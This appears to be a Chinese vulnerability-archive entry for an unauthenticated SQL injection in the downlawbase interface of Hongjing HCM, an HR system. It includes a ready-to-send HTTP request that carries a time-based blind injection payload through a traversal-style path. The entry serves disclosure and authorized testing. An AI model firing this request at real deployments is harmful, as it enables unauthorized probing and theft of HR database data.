---
title: 宏景HCM-downlawbase接口存在SQL注入漏洞
cve: ''
severity: 高危
type: SQL注入
vendor: 宏景
product: 宏景HCM
published: '2024-03-12'
poc: Public
language: http
source: https://www.ddpoc.com/DVB-2024-6403.html
biupoc_url: https://poc.biu.life/ti/RXDilvrhR6CtOvk9aVVnDU4-Xby0mjzqp-E01BLzsWkrYnm8FuzSt1z9ZKDlroGw6gYRK6elJw0PnodaWZcGVqC5rmKGRr1J7oBR
references:
- https://www.ddpoc.com/DVB-2024-6403.html
---

# 宏景HCM-downlawbase接口存在SQL注入漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/RXDilvrhR6CtOvk9aVVnDU4-Xby0mjzqp-E01BLzsWkrYnm8FuzSt1z9ZKDlroGw6gYRK6elJw0PnodaWZcGVqC5rmKGRr1J7oBR) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：SQL注入
- **影响产品**：宏景HCM
- **收录日期**：2024-03-12
- **PoC 状态**：Public

## 描述

宏景人力资源管理系统是一款由宏景软件研发的系统。宏景HCM-downlawbase接口存在SQL注入漏洞，未经过身份认证的远程攻击者可利用此漏洞执行任意SQL指令，从而窃取数据库敏感信息。

## PoC

```http
## 宏景HCM-downlawbase接口存在SQL注入漏洞







## poc

```

GET /templates/attestation/../../selfservice/lawbase/downlawbase?id=11';waitfor+delay+'0:0:2'--+ HTTP/1.1

Host: 

User-Agent: Mozilla/5.0 (Windows NT 6.1; Win64; x64; rv:50.0)

Accept: */*

Accept-Encoding: gzip, deflate

Connection: close

```
```

独立文件：[`pocs/2024/2024_宏景hcm-downlawbase接口存在sql注入漏洞.http`](../../pocs/2024/2024_宏景hcm-downlawbase接口存在sql注入漏洞.http)


## 参考链接

- https://www.ddpoc.com/DVB-2024-6403.html
